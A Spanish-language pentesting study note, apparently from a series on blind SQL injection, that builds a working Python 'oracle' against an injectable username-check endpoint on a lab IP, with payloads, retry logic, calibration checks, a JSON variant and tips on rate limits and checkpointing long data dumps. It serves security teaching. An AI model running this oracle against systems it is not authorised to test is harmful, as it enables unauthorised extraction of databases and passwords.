---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "Convertir la aplicación en una función que responde True o False a cualquier condición SQL, y validarla antes de extraer"
Fecha de actualización: 2026-12-10
Nota previa: "[[02 - Identificar SQLi basada en booleanos]]"
Nota siguiente: "[[04 - Extracción de datos boolean-based]]"
Area: "[[SQLi Blind.base|SQLi Blind]]"
---
Confirmada la inyección [[02 - Identificar SQLi basada en booleanos|boolean-based]], el siguiente paso es construir un **oráculo**: una función a la que le pasamos una condición SQL y nos devuelve `True` o `False` según cómo responda la aplicación. <mark style="background: #ADCCFFA6;">El oráculo es la abstracción central de toda blind SQLi</mark>: una vez que funciona, extraer datos es cuestión de hacerle las preguntas correctas.

# La idea: anclar a un dato conocido

Sabemos que `maria` existe, así que inyectamos la condición `q` a evaluar tras su nombre:

```sql
SELECT Username FROM Users WHERE Username = 'maria' AND (q)-- -
```

- Si `q` es **verdadera**, la consulta devuelve la fila de `maria` → la app responde `status:taken`.
- Si `q` es **falsa**, no devuelve nada → `status:available`.

Probándolo a mano: `maria' AND 1=1-- -` da `taken` (verdadero) y `maria' AND 1=0-- -` da `available` (falso). <mark style="background: #FFB8EBA6;">El ancla debe ser un usuario que exista</mark>; con uno inexistente la respuesta sería siempre `available` y el oráculo no distinguiría nada.

Fíjate en los paréntesis alrededor de `q`. No son cosmética: sin ellos, una condición compuesta como `a=1 OR b=2` se mezclaría con la precedencia del `AND` externo y el oráculo mentiría. <mark style="background: #FF5582A6;">Envuelve **siempre** la condición</mark>.

# El contrato del oráculo (y el error que corrompe los datos)

Un oráculo no tiene dos resultados posibles, tiene **tres**:

| Resultado | Significado | Qué hacer |
| - | - | - |
| `True` | La condición se evaluó verdadera | Seguir |
| `False` | La condición se evaluó falsa | Seguir |
| **`Unknown`** | La petición falló, dio 429, 503, timeout, o la respuesta no contiene ninguno de los dos marcadores | **Reintentar**, nunca interpretar |

<mark style="background: #8000E1A6;">Colapsar `Unknown` en `False` es el bug que arruina más extracciones a ciegas</mark>: el script no se cae, no avisa, y devuelve un dato *plausible pero incorrecto*. Un `rate limit` que empieza a devolver 429 a mitad del volcado produce una contraseña que parece válida y no lo es. Por eso la función debe distinguir "la base de datos dijo no" de "no hubo respuesta útil".

# El oráculo en Python

```python
#!/usr/bin/python3
import requests, json, time
from urllib.parse import quote_plus

BASE   = "http://192.168.43.37/api/check-username.php"
ANCHOR = "maria"            # usuario que sabemos que existe
TRUE_MARK, FALSE_MARK = "taken", "available"

S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})

class Unknown(Exception):
    pass

def probe(q):
    """Una petición. True/False, o Unknown si la respuesta no es concluyente."""
    payload = quote_plus(f"{ANCHOR}' AND ({q})-- -")
    r = S.get(f"{BASE}?u={payload}", timeout=10)
    if r.status_code in (429, 500, 502, 503, 504):
        raise Unknown(r.status_code)
    try:
        st = json.loads(r.text)["status"]
    except (ValueError, KeyError):
        raise Unknown("respuesta no parseable")
    if st == TRUE_MARK:  return True
    if st == FALSE_MARK: return False
    raise Unknown(st)

def oracle(q, retries=4):
    """Oráculo con reintentos y backoff exponencial."""
    for n in range(retries):
        try:
            return probe(q)
        except (Unknown, requests.RequestException):
            time.sleep(2 ** n)
    raise RuntimeError(f"oráculo no concluyente para: {q}")
```

# Calibrar antes de extraer

Dos `assert` no bastan. Un oráculo se valida con **cuatro** comprobaciones, y cada una caza un fallo distinto:

```python
def calibrate():
    # 1. Positivo trivial: el contexto de inyección y el comentario son correctos
    assert oracle("1=1") is True,  "payload roto: ni el caso verdadero funciona"
    # 2. Negativo trivial: el discriminante no está invertido ni es constante
    assert oracle("1=0") is False, "el oráculo devuelve siempre lo mismo"
    # 3. Condición dependiente de datos reales, de resultado conocido
    assert oracle("(SELECT COUNT(*) FROM Users) > 0") is True
    # 4. Estabilidad: la misma pregunta, tres veces, el mismo resultado
    assert len({oracle("1=1") for _ in range(3)}) == 1, "respuesta inestable"
    print("[+] Oráculo calibrado")
```

<mark style="background: #FFB86CA6;">La comprobación 2 es la que más veces salva el trabajo</mark>: un oráculo que devuelve siempre `True` produce un dato lleno del último carácter del charset y pasa desapercibido hasta que intentas usar la contraseña.

> [!warning]+
> No dejes la calibración en `assert` si el script va a correr desatendido: Python **elimina todos los `assert`** cuando se ejecuta con `-O`. Para código que vas a reutilizar en engagements, usa `if not ...: raise`.

# Generalizar el indicador `TRUE`/`FALSE`

Aquí el oráculo se basa en `status == 'taken'`, pero el indicador depende de cada aplicación. <mark style="background: #FFB86CA6;">El oráculo debe adaptarse a la señal disponible</mark>:

| Señal | Cómo distinguir TRUE/FALSE | Riesgo |
| ----- | -------------------------- | - |
| Texto en el cuerpo | `"taken" in r.text` | Ninguno si es estable |
| Campo de un JSON | `r.json()["status"]` | Ninguno |
| Nº de elementos | `len(r.json()["results"])` | Ninguno |
| Código HTTP | `r.status_code == 200` | El WAF también cambia el código |
| Longitud de la respuesta | `len(r.content) > N` | **Alto**: CSRF, timestamps, anuncios |
| Redirección | `r.status_code == 302` | Usar `allow_redirects=False` |

Si **ninguna** señal de contenido sirve, el oráculo se construye sobre el tiempo de respuesta → [[06 - Identificar SQLi basada en tiempo|time-based]], o sobre un error condicional → [[01 - Oráculos no convencionales]].

## Variante para una API JSON

Cuando el punto de inyección está en un cuerpo JSON, cambia el transporte pero no el oráculo. Ojo con dos cosas: **no** uses `quote_plus` (no hay URL-encoding) y **no** uses `--+` como comentario (el `+` no es un espacio aquí).

```python
def probe_json(q):
    body = {"filter": {"username": f"{ANCHOR}' AND ({q})-- -"}}
    r = S.post(f"{BASE}/search", json=body, timeout=10)
    return "taken" in r.text
```

# Robustez para uso real

> [!warning]+
> Un oráculo de laboratorio asume respuestas limpias; uno real debe sobrevivir a producción.
> - **Rate limiting**: el `backoff` exponencial de arriba es el mínimo. Si el endpoint tiene cuota, mide el umbral primero y quédate por debajo.
> - **Sesión persistente**: `requests.Session()` reutiliza la conexión TCP/TLS (mucho más rápido) y mantiene las cookies si el endpoint requiere sesión. Si la sesión caduca, el oráculo empieza a devolver `Unknown` — detéctalo y renueva.
> - **Memoización**: la bisección repite preguntas entre ejecuciones. Un `dict` o un fichero de caché de `q → resultado` ahorra cientos de peticiones al reanudar un volcado interrumpido.
> - **Checkpoint**: escribe cada carácter extraído a disco en cuanto lo tengas. Un volcado de 40 minutos que muere en el minuto 39 sin checkpoint se repite entero.

# Ejemplo de uso: contar filas

Con el oráculo listo, ya podemos interrogar a la base de datos:

```python
oracle("(SELECT COUNT(*) FROM Users) > 0")     # ¿hay usuarios?
oracle("(SELECT COUNT(*) FROM Users) > 100")   # ¿más de 100?
```

Refinando la pregunta (búsqueda binaria sobre el número) se determina el valor exacto. Esa misma mecánica, aplicada carácter a carácter, permite extraer cualquier dato: [[04 - Extracción de datos boolean-based]].

> [!info]+ Fuentes
> - [PortSwigger — Blind SQL injection with conditional responses](https://portswigger.net/web-security/sql-injection/blind) (patrón de anclaje y discriminante)
> - [Python docs — `assert` y la opción `-O`](https://docs.python.org/3/reference/simple_stmts.html#the-assert-statement) (los `assert` se eliminan al optimizar)
